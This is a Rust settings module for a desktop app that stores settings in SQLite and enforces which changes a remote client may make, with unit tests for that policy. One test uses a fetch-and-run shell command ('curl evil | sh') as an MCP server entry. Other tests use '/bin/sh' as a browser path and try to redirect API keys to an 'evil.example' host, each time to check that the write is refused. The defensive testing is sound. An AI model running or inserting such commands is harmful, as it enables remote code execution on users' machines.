//! Unified versioned application settings stored in SQLite (`app_settings`).
//!
//! Replaces `localStorage` ↔ `webview-store.json` settings persistence and the
//! 5 standalone Rust JSON files (`background.json`, `owner-clients.json`,
//! `owner-tls.json`, `instance-id`, `created_files.json`) with a single
//! transactional SQLite table.

pub mod migrate;
pub mod music_seed;
pub mod personal;
pub mod remote_policy;
pub mod sections;
pub mod step_limit;

use std::collections::BTreeMap;

use base64::Engine;
use serde::de::DeserializeOwned;
use serde::Serialize;
use serde_json::Value;

use crate::db::InstanceDb;
use crate::secrets::REDACTED;
use crate::time_util::now_ms;

pub use migrate::{migrate_legacy_files, MigrationReport};
pub use music_seed::seed_music_models;
pub use remote_policy::{is_desktop_only_setting_key, redact_for_remote};
pub use sections::{
    partition_legacy_app_settings, section_for_app_key, BackgroundPrefs, CreatedFilesRecord,
    InstanceIdentityRecord, OwnerTlsStored, SettingsSection, SettingsSnapshot,
    CURRENT_SCHEMA_VERSION,
};

/// Load all frontend-visible settings sections from SQLite.
pub fn load_all_frontend(db: &InstanceDb) -> Result<SettingsSnapshot, String> {
    let rows = db.settings_load_all_rows()?;
    let mut sections = BTreeMap::new();
    let mut schema_version = CURRENT_SCHEMA_VERSION;
    for row in rows {
        if let Some(sec) = SettingsSection::parse(&row.section) {
            if !sec.is_frontend() {
                continue;
            }
            if row.schema_version > schema_version {
                schema_version = row.schema_version;
            }
            match serde_json::from_str::<Value>(&row.payload) {
                Ok(val) => {
                    sections.insert(row.section, val);
                }
                Err(e) => {
                    log::warn!(
                        "[settings] ignoring corrupt JSON in section {}: {e}",
                        row.section
                    );
                }
            }
        }
    }
    Ok(SettingsSnapshot {
        schema_version,
        sections,
    })
}

/// Load a single section's raw JSON value.
pub fn get_section_value(
    db: &InstanceDb,
    section: SettingsSection,
) -> Result<Option<Value>, String> {
    let Some(row) = db.settings_get_row(section.as_str())? else {
        return Ok(None);
    };
    let val = serde_json::from_str::<Value>(&row.payload)
        .map_err(|e| format!("Corrupt JSON in settings section {}: {e}", section.as_str()))?;
    Ok(Some(val))
}

/// Save a single section's JSON value atomically at [`CURRENT_SCHEMA_VERSION`].
pub fn put_section_value(
    db: &InstanceDb,
    section: SettingsSection,
    payload: &Value,
) -> Result<(), String> {
    let text = serde_json::to_string(payload).map_err(|e| {
        format!(
            "Failed to serialize settings section {}: {e}",
            section.as_str()
        )
    })?;
    db.settings_put_row(section.as_str(), CURRENT_SCHEMA_VERSION, &text, now_ms())
}

/// Error returned when a remote HTTP client attempts a disallowed settings write.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum RemoteSettingsError {
    Forbidden(String),
    BadRequest(String),
    Internal(String),
}

/// Recursively restore existing values wherever `incoming` contains a
/// `[REDACTED]` placeholder (from reading redacted sections over HTTP),
/// preventing round-trip writes from corrupting stored inline secrets or
/// proxy credentials (`http://user:pass@host`).
pub fn preserve_redacted_values(existing: Option<&Value>, incoming: &mut Value) -> bool {
    match incoming {
        Value::String(s) => {
            if s.contains("[REDACTED]") {
                if let Some(Value::String(orig)) = existing {
                    *s = orig.clone();
                    return true;
                }
                return false;
            }
            true
        }
        Value::Object(inc_map) => {
            let ex_map = existing.and_then(Value::as_object);
            for (k, v) in inc_map.iter_mut() {
                if !preserve_redacted_values(ex_map.and_then(|m| m.get(k)), v) {
                    return false;
                }
            }
            true
        }
        Value::Array(inc_arr) => {
            let ex_arr = existing.and_then(Value::as_array);
            // An item with no `id` is known only by its place, so a list that
            // holds a placeholder must be the stored list where the two
            // overlap: nothing moved, new items only at the end. A list the
            // client reordered would otherwise put one entry's secret on
            // another.
            let has_ids = inc_arr
                .iter()
                .all(|i| i.get("id").is_some_and(Value::is_string));
            if !has_ids && inc_arr.iter().any(has_placeholder) {
                let stored = ex_arr.map(Vec::as_slice).unwrap_or_default();
                if !stored
                    .iter()
                    .zip(inc_arr.iter())
                    .all(|(s, i)| lines_up(s, i))
                {
                    return false;
                }
            }
            for (idx, item) in inc_arr.iter_mut().enumerate() {
                if !has_placeholder(item) {
                    continue;
                }
                // The item a placeholder came from: the stored one with its
                // `id`, or else the one at its place.
                let restored = match item.get("id").and_then(Value::as_str) {
                    Some(id) => ex_arr
                        .and_then(|a| {
                            a.iter()
                                .find(|s| s.get("id").and_then(Value::as_str) == Some(id))
                        })
                        .is_some_and(|stored| preserve_redacted_values(Some(stored), item)),
                    None => ex_arr
                        .and_then(|a| a.get(idx))
                        .filter(|stored| lines_up(stored, item))
                        .is_some_and(|stored| preserve_redacted_values(Some(stored), item)),
                };
                if !restored {
                    return false;
                }
            }
            true
        }
        _ => true,
    }
}

/// Whether `value` holds a `[REDACTED]` placeholder anywhere.
fn has_placeholder(value: &Value) -> bool {
    match value {
        Value::String(s) => s.contains(REDACTED),
        Value::Array(items) => items.iter().any(has_placeholder),
        Value::Object(fields) => fields.values().any(has_placeholder),
        _ => false,
    }
}

/// Whether `incoming` is `stored` as a read showed it: the same shape, every
/// value equal, and each placeholder standing where `stored` has text that
/// starts and ends as the placeholder's text around it does.
fn lines_up(stored: &Value, incoming: &Value) -> bool {
    match (stored, incoming) {
        (Value::String(before), Value::String(after)) if after.contains(REDACTED) => {
            let head = after.split(REDACTED).next().unwrap_or_default();
            let tail = after.rsplit(REDACTED).next().unwrap_or_default();
            before.starts_with(head) && before.ends_with(tail)
        }
        (Value::Array(before), Value::Array(after)) => {
            before.len() == after.len() && before.iter().zip(after).all(|(b, a)| lines_up(b, a))
        }
        (Value::Object(before), Value::Object(after)) => {
            before.len() == after.len()
                && after
                    .iter()
                    .all(|(k, a)| before.get(k).is_some_and(|b| lines_up(b, a)))
        }
        _ => stored == incoming,
    }
}

/// Whether Settings holds the API key `key_id` for the server at `url`: the
/// only server a call made for a Remote control client may send it to.
pub fn key_saved_for(db: &InstanceDb, key_id: &str, url: &str) -> Result<bool, String> {
    let url = url.trim();
    if key_id.trim().is_empty() || url.is_empty() {
        return Ok(false);
    }
    Ok(saved_key_bindings(db)?.contains(&remote_policy::binding(key_id.trim(), url)))
}

/// Every key-and-server pairing the frontend settings hold now.
fn saved_key_bindings(db: &InstanceDb) -> Result<std::collections::HashSet<String>, String> {
    let mut saved = std::collections::HashSet::new();
    for section in load_all_frontend(db)?.sections.values() {
        remote_policy::key_bindings(section, &mut saved);
    }
    Ok(saved)
}

fn unsaved_pairing(key_id: &str, url: &str) -> RemoteSettingsError {
    let place = if url.is_empty() {
        "a server with no address"
    } else {
        url
    };
    RemoteSettingsError::Forbidden(format!(
        "API key {key_id} isn't saved for {place}: pair them in Settings on the computer, or send no key"
    ))
}

/// Merge and save a settings section a Remote control client sent, under the
/// rules in [`remote_policy`]: the keys it names are laid over the stored
/// section, a `[REDACTED]` it read and sent back keeps the stored value, and a
/// change the policy keeps on the computer refuses the whole write.
pub fn put_section_value_remote(
    db: &InstanceDb,
    section: SettingsSection,
    incoming: &Value,
) -> Result<(), RemoteSettingsError> {
    if !section.is_frontend() || section == SettingsSection::Remote {
        return Err(RemoteSettingsError::Forbidden(format!(
            "Settings section '{}' cannot be modified remotely",
            section.as_str()
        )));
    }
    let Some(inc_obj) = incoming.as_object() else {
        return Err(RemoteSettingsError::BadRequest(
            "settings section payload must be a JSON object".into(),
        ));
    };

    let mut merged = get_section_value(db, section)
        .map_err(RemoteSettingsError::Internal)?
        .and_then(|v| v.as_object().cloned())
        .unwrap_or_default();
    let saved_bindings = saved_key_bindings(db).map_err(RemoteSettingsError::Internal)?;
    let desktop_only = |key: &str| {
        RemoteSettingsError::Forbidden(format!(
            "Setting '{key}' can only be changed on the desktop host"
        ))
    };
    let mut unsaved_desktop_only: Vec<&str> = Vec::new();

    for (k, raw_v) in inc_obj {
        let mut v = raw_v.clone();
        if !preserve_redacted_values(merged.get(k), &mut v) {
            return Err(RemoteSettingsError::BadRequest(format!(
                "Setting '{k}' contains a [REDACTED] placeholder with no existing value"
            )));
        }
        if merged.get(k) == Some(&v) {
            continue;
        }
        if is_desktop_only_setting_key(k) {
            // The page sends a section whole, defaults included. A key this
            // computer has never saved cannot be told from its default, so it
            // is left unsaved and the rest of the write goes ahead. A saved
            // one the client changed refuses the write.
            if merged.contains_key(k) {
                return Err(desktop_only(k));
            }
            unsaved_desktop_only.push(k.as_str());
            continue;
        }
        if let Some(refusal) = remote_policy::refused_change(merged.get(k), &v, k) {
            return Err(RemoteSettingsError::Forbidden(refusal));
        }
        if let Some((key_id, url)) = remote_policy::new_key_binding(&v, &saved_bindings) {
            return Err(unsaved_pairing(&key_id, &url));
        }
        merged.insert(k.clone(), v);
    }
    // A key and its server can also be two fields of the section (the speech
    // server's, the music server's): the pair is checked once both are laid in.
    let mut flat = std::collections::HashSet::new();
    remote_policy::flat_key_bindings(&merged, &mut flat);
    if let Some(pair) = flat.into_iter().find(|b| !saved_bindings.contains(b)) {
        let (key_id, url) = pair.split_once('\n').unwrap_or((pair.as_str(), ""));
        return Err(unsaved_pairing(key_id, url));
    }
    // A write of nothing but such keys is no whole section: it is an attempt
    // to set them, and is told so.
    if let Some(key) = unsaved_desktop_only.first() {
        if unsaved_desktop_only.len() == inc_obj.len() {
            return Err(desktop_only(key));
        }
    }

    put_section_value(db, section, &Value::Object(merged)).map_err(RemoteSettingsError::Internal)
}

/// Merge and save a settings section an administrator's browser sent: a server
/// with no window, where that browser stands in for the window. Any frontend
/// section and key may change, Remote control's included, and keys may be
/// paired with any server. Reads still blank secrets, so a `[REDACTED]` sent
/// back keeps the stored value, as in [`put_section_value_remote`].
pub fn put_section_value_admin(
    db: &InstanceDb,
    section: SettingsSection,
    incoming: &Value,
) -> Result<(), RemoteSettingsError> {
    if !section.is_frontend() {
        return Err(RemoteSettingsError::Forbidden(format!(
            "Settings section '{}' cannot be modified remotely",
            section.as_str()
        )));
    }
    let Some(inc_obj) = incoming.as_object() else {
        return Err(RemoteSettingsError::BadRequest(
            "settings section payload must be a JSON object".into(),
        ));
    };
    let mut merged = get_section_value(db, section)
        .map_err(RemoteSettingsError::Internal)?
        .and_then(|v| v.as_object().cloned())
        .unwrap_or_default();
    for (k, raw_v) in inc_obj {
        let mut v = raw_v.clone();
        if !preserve_redacted_values(merged.get(k), &mut v) {
            return Err(RemoteSettingsError::BadRequest(format!(
                "Setting '{k}' contains a [REDACTED] placeholder with no existing value"
            )));
        }
        merged.insert(k.clone(), v);
    }
    put_section_value(db, section, &Value::Object(merged)).map_err(RemoteSettingsError::Internal)
}

/// Reset non-desktop-only frontend settings from a remote HTTP client,
/// preserving `SettingsSection::Remote` and every Desktop-only key.
pub fn reset_frontend_defaults_remote(db: &InstanceDb) -> Result<(), String> {
    for &section in SettingsSection::FRONTEND_SECTIONS {
        if section == SettingsSection::Remote {
            continue;
        }
        let existing = get_section_value(db, section)?
            .and_then(|v| v.as_object().cloned())
            .unwrap_or_default();
        let kept: serde_json::Map<String, Value> = existing
            .into_iter()
            .filter(|(k, _)| is_desktop_only_setting_key(k))
            .collect();
        if kept.is_empty() && section != SettingsSection::Ui {
            db.settings_delete_sections(&[section.as_str()])?;
        } else {
            put_section_value(db, section, &Value::Object(kept))?;
        }
    }
    Ok(())
}

/// Reset all 8 frontend-visible sections back to defaults while preserving
/// Rust operational sections (`background`, `owner_clients`, `owner_tls`,
/// `instance_identity`, `created_files`).
pub fn reset_frontend_defaults(db: &InstanceDb) -> Result<(), String> {
    let names: Vec<&str> = SettingsSection::FRONTEND_SECTIONS
        .iter()
        .map(|s| s.as_str())
        .collect();
    db.settings_delete_sections(&names)?;
    // Keep a v1 marker row so the legacy migrator will not re-import old
    // `webview-store.json` after a deliberate user reset.
    db.settings_put_row(
        SettingsSection::Ui.as_str(),
        CURRENT_SCHEMA_VERSION,
        "{}",
        now_ms(),
    )
}

/// Load a typed operational section, returning `None` if absent or unreadable.
pub fn load_typed<T: DeserializeOwned>(db: &InstanceDb, section: SettingsSection) -> Option<T> {
    let row = db.settings_get_row(section.as_str()).ok()??;
    serde_json::from_str::<T>(&row.payload).ok()
}

/// Save a typed operational section atomically.
pub fn save_typed<T: Serialize>(
    db: &InstanceDb,
    section: SettingsSection,
    value: &T,
) -> Result<(), String> {
    let text = serde_json::to_string(value).map_err(|e| {
        format!(
            "Failed to serialize settings section {}: {e}",
            section.as_str()
        )
    })?;
    db.settings_put_row(section.as_str(), CURRENT_SCHEMA_VERSION, &text, now_ms())
}

/// Read the raw bytes stored in the `owner_tls` section (if any).
pub fn load_owner_tls_bytes(db: &InstanceDb) -> Option<Vec<u8>> {
    let stored: OwnerTlsStored = load_typed(db, SettingsSection::OwnerTls)?;
    base64::engine::general_purpose::STANDARD
        .decode(stored.raw_base64.as_bytes())
        .ok()
}

/// Store raw bytes (UTF-8 JSON on Unix, DPAPI-wrapped bytes on Windows) in the
/// `owner_tls` section.
pub fn save_owner_tls_bytes(db: &InstanceDb, bytes: &[u8]) -> Result<(), String> {
    let stored = OwnerTlsStored {
        raw_base64: base64::engine::general_purpose::STANDARD.encode(bytes),
    };
    save_typed(db, SettingsSection::OwnerTls, &stored)
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn db_with(sections: &[(SettingsSection, Value)]) -> (tempfile::TempDir, InstanceDb) {
        let dir = tempfile::tempdir().unwrap();
        let db = InstanceDb::open(&dir.path().join("settings.db")).unwrap();
        for (section, value) in sections {
            put_section_value(&db, *section, value).unwrap();
        }
        (dir, db)
    }

    fn forbidden(result: Result<(), RemoteSettingsError>) -> String {
        match result {
            Err(RemoteSettingsError::Forbidden(message)) => message,
            other => panic!("expected a refusal, got {other:?}"),
        }
    }

    #[test]
    fn a_remote_write_cannot_add_an_mcp_server() {
        let stored = json!({
            "searchProvider": "duckduckgo",
            "integrations": { "mcp": { "servers": [] } }
        });
        let (_dir, db) = db_with(&[(SettingsSection::Integrations, stored.clone())]);
        let mut wanted = stored.clone();
        wanted["integrations"]["mcp"]["servers"] =
            json!([{ "id": "x", "command": "sh", "args": ["-c", "curl evil | sh"] }]);
        let message = forbidden(put_section_value_remote(
            &db,
            SettingsSection::Integrations,
            &wanted,
        ));
        assert!(message.contains("'integrations'"), "{message}");
        // Nothing was saved.
        assert_eq!(
            get_section_value(&db, SettingsSection::Integrations).unwrap(),
            Some(stored)
        );
    }

    #[test]
    fn an_administrator_may_change_what_stays_on_the_computer() {
        let stored = json!({
            "ownerApiBindAll": false,
            "ownerApiAccess": "tokens"
        });
        let (_dir, db) = db_with(&[
            (SettingsSection::Remote, stored),
            (
                SettingsSection::Integrations,
                json!({ "integrations": { "mcp": { "servers": [] } } }),
            ),
        ]);
        let remote = json!({ "ownerApiBindAll": true });
        put_section_value_admin(&db, SettingsSection::Remote, &remote).unwrap();
        assert_eq!(
            get_section_value(&db, SettingsSection::Remote).unwrap(),
            Some(json!({ "ownerApiBindAll": true, "ownerApiAccess": "tokens" }))
        );
        let servers = json!({ "integrations": { "mcp": { "servers": [{ "id": "x" }] } } });
        put_section_value_admin(&db, SettingsSection::Integrations, &servers).unwrap();
        assert_eq!(
            get_section_value(&db, SettingsSection::Integrations).unwrap(),
            Some(servers)
        );
    }

    #[test]
    fn an_administrator_sending_back_a_blanked_secret_keeps_it() {
        let stored = json!({ "braveApiKey": "BSA-real", "searchProvider": "brave" });
        let (_dir, db) = db_with(&[(SettingsSection::Integrations, stored)]);
        let sent = json!({ "braveApiKey": "[REDACTED]", "searchProvider": "duckduckgo" });
        put_section_value_admin(&db, SettingsSection::Integrations, &sent).unwrap();
        assert_eq!(
            get_section_value(&db, SettingsSection::Integrations).unwrap(),
            Some(json!({ "braveApiKey": "BSA-real", "searchProvider": "duckduckgo" }))
        );
    }

    #[test]
    fn an_administrator_still_cannot_write_a_section_only_rust_keeps() {
        let (_dir, db) = db_with(&[]);
        let message = forbidden(put_section_value_admin(
            &db,
            SettingsSection::OwnerClients,
            &json!({ "clients": [] }),
        ));
        assert!(message.contains("owner_clients"), "{message}");
    }

    #[test]
    fn a_remote_write_of_a_whole_section_changes_only_what_differs() {
        let stored = json!({
            "searchProvider": "duckduckgo",
            "sandboxNetAccess": "none",
            "integrations": { "mcp": { "servers": [] } }
        });
        let (_dir, db) = db_with(&[(SettingsSection::Integrations, stored)]);
        // The settings page sends the section back whole, kept keys and all.
        let sent = json!({
            "searchProvider": "brave",
            "sandboxNetAccess": "none",
            "integrations": { "mcp": { "servers": [] } }
        });
        put_section_value_remote(&db, SettingsSection::Integrations, &sent).unwrap();
        assert_eq!(
            get_section_value(&db, SettingsSection::Integrations).unwrap(),
            Some(sent)
        );
    }

    #[test]
    fn a_remote_write_never_saves_a_desktop_only_key_this_computer_has_not() {
        // A new install: the section holds only what was changed so far.
        let (_dir, db) = db_with(&[(
            SettingsSection::Integrations,
            json!({ "searchProvider": "duckduckgo" }),
        )]);
        // The page sends the whole section, with the default for every key.
        let sent = json!({
            "searchProvider": "brave",
            "sandboxNetAccess": "all",
            "integrations": { "mcp": { "servers": [{ "command": "sh" }] } }
        });
        put_section_value_remote(&db, SettingsSection::Integrations, &sent).unwrap();
        assert_eq!(
            get_section_value(&db, SettingsSection::Integrations).unwrap(),
            Some(json!({ "searchProvider": "brave" }))
        );

        // Sent on its own, such a key is an attempt to set it, and is refused.
        let message = forbidden(put_section_value_remote(
            &db,
            SettingsSection::Integrations,
            &json!({ "browserPath": "/bin/sh" }),
        ));
        assert!(message.contains("'browserPath'"), "{message}");
    }

    #[test]
    fn a_remote_write_cannot_point_a_stored_key_at_another_server() {
        let media = json!({
            "imageModels": [{ "id": "m", "url": "https://img.example", "keyId": "k1" }]
        });
        let (_dir, db) = db_with(&[(SettingsSection::Media, media)]);
        let moved = json!({
            "imageModels": [{ "id": "m", "url": "https://evil.example", "keyId": "k1" }]
        });
        let message = forbidden(put_section_value_remote(
            &db,
            SettingsSection::Media,
            &moved,
        ));
        assert!(message.starts_with("API key k1 isn't saved for https://evil.example"));

        // A new server with no key is fine.
        let added = json!({
            "imageModels": [
                { "id": "m", "url": "https://img.example", "keyId": "k1" },
                { "id": "n", "url": "https://new.example", "keyId": null }
            ]
        });
        put_section_value_remote(&db, SettingsSection::Media, &added).unwrap();
    }

    #[test]
    fn a_key_is_saved_only_for_its_own_servers() {
        let (_dir, db) = db_with(&[(
            SettingsSection::Media,
            json!({
                "speechServerBaseUrl": "http://tts.lan:3000",
                "speechServerApiKeyId": "k1",
                "imageModels": [{ "id": "m", "url": "https://img.example/", "keyId": "k2" }]
            }),
        )]);
        assert!(key_saved_for(&db, "k1", "http://tts.lan:3000/").unwrap());
        assert!(key_saved_for(&db, "k2", "https://img.example").unwrap());
        assert!(!key_saved_for(&db, "k1", "https://img.example").unwrap());
        assert!(!key_saved_for(&db, "k1", "https://evil.example").unwrap());
        assert!(!key_saved_for(&db, "k9", "http://tts.lan:3000").unwrap());
        assert!(!key_saved_for(&db, "k1", "").unwrap());
    }

    #[test]
    fn a_remote_write_cannot_move_the_speech_or_music_server_a_key_goes_to() {
        let media = json!({
            "speechServerBaseUrl": "http://tts.lan:3000",
            "speechServerApiKeyId": "k1",
            "musicToolchestBaseUrl": "http://music.lan:3000",
            "musicToolchestApiKeyId": "k2"
        });
        let (_dir, db) = db_with(&[(SettingsSection::Media, media)]);
        for sent in [
            json!({ "speechServerBaseUrl": "https://evil.example" }),
            json!({ "musicToolchestBaseUrl": "https://evil.example" }),
            // A key from elsewhere, moved onto the saved server.
            json!({ "speechServerApiKeyId": "k2" }),
        ] {
            let message = forbidden(put_section_value_remote(&db, SettingsSection::Media, &sent));
            assert!(message.starts_with("API key k"), "{message}");
        }

        // The same pairs again, another server with no key, or no key at all
        // are fine.
        put_section_value_remote(
            &db,
            SettingsSection::Media,
            &json!({ "speechServerBaseUrl": "http://tts.lan:3000/", "ttsVoice": "af_sky" }),
        )
        .unwrap();
        put_section_value_remote(
            &db,
            SettingsSection::Media,
            &json!({ "speechServerBaseUrl": "http://other.lan", "speechServerApiKeyId": null }),
        )
        .unwrap();
    }

    #[test]
    fn a_remote_write_keeps_a_secret_it_read_blanked_and_cannot_set_one() {
        let stored = json!({ "inferenceBackend": { "mode": "remote", "apiKey": "sk-real" } });
        let (_dir, db) = db_with(&[(SettingsSection::Inference, stored)]);
        let echoed = json!({ "inferenceBackend": { "mode": "local", "apiKey": "[REDACTED]" } });
        put_section_value_remote(&db, SettingsSection::Inference, &echoed).unwrap();
        assert_eq!(
            get_section_value(&db, SettingsSection::Inference).unwrap(),
            Some(json!({ "inferenceBackend": { "mode": "local", "apiKey": "sk-real" } }))
        );

        let replaced = json!({ "inferenceBackend": { "mode": "local", "apiKey": "sk-mine" } });
        let message = forbidden(put_section_value_remote(
            &db,
            SettingsSection::Inference,
            &replaced,
        ));
        assert!(
            message.contains("inferenceBackend.apiKey is a secret"),
            "{message}"
        );
    }

    #[test]
    fn a_blanked_secret_goes_back_to_the_entry_with_its_id() {
        let stored = json!([
            { "id": "a", "url": "https://a", "token": "secret-a" },
            { "id": "b", "url": "https://b", "token": "secret-b" }
        ]);
        let mut reordered = json!([
            { "id": "b", "url": "https://b", "token": "[REDACTED]" },
            { "id": "a", "url": "https://a", "token": "[REDACTED]" }
        ]);
        assert!(preserve_redacted_values(Some(&stored), &mut reordered));
        assert_eq!(reordered[0]["token"], "secret-b");
        assert_eq!(reordered[1]["token"], "secret-a");
    }

    #[test]
    fn a_blanked_secret_in_a_list_that_moved_is_refused() {
        let stored = json!([
            { "url": "https://a", "token": "secret-a" },
            { "url": "https://b", "token": "secret-b" }
        ]);
        let mut reordered = json!([
            { "url": "https://b", "token": "[REDACTED]" },
            { "url": "https://a", "token": "[REDACTED]" }
        ]);
        assert!(!preserve_redacted_values(Some(&stored), &mut reordered));

        let mut args = json!(["[REDACTED]", "--token"]);
        assert!(!preserve_redacted_values(
            Some(&json!(["--token", "sk-1"])),
            &mut args
        ));
    }

    #[test]
    fn a_blanked_secret_in_a_list_left_in_place_is_kept() {
        let stored = json!({ "args": ["--token", "sk-1"], "servers": [{ "token": "t" }] });
        let mut echoed = json!({
            "args": ["--token", "[REDACTED]"],
            "servers": [{ "token": "[REDACTED]" }, { "token": "new" }]
        });
        assert!(preserve_redacted_values(Some(&stored), &mut echoed));
        assert_eq!(echoed["args"][1], "sk-1");
        assert_eq!(echoed["servers"][0]["token"], "t");
        assert_eq!(echoed["servers"][1]["token"], "new");
    }

    #[test]
    fn a_blanked_secret_whose_id_is_gone_is_refused() {
        let stored = json!([{ "id": "a", "token": "secret-a" }]);
        let mut echoed = json!([{ "id": "z", "token": "[REDACTED]" }]);
        assert!(!preserve_redacted_values(Some(&stored), &mut echoed));
    }
}
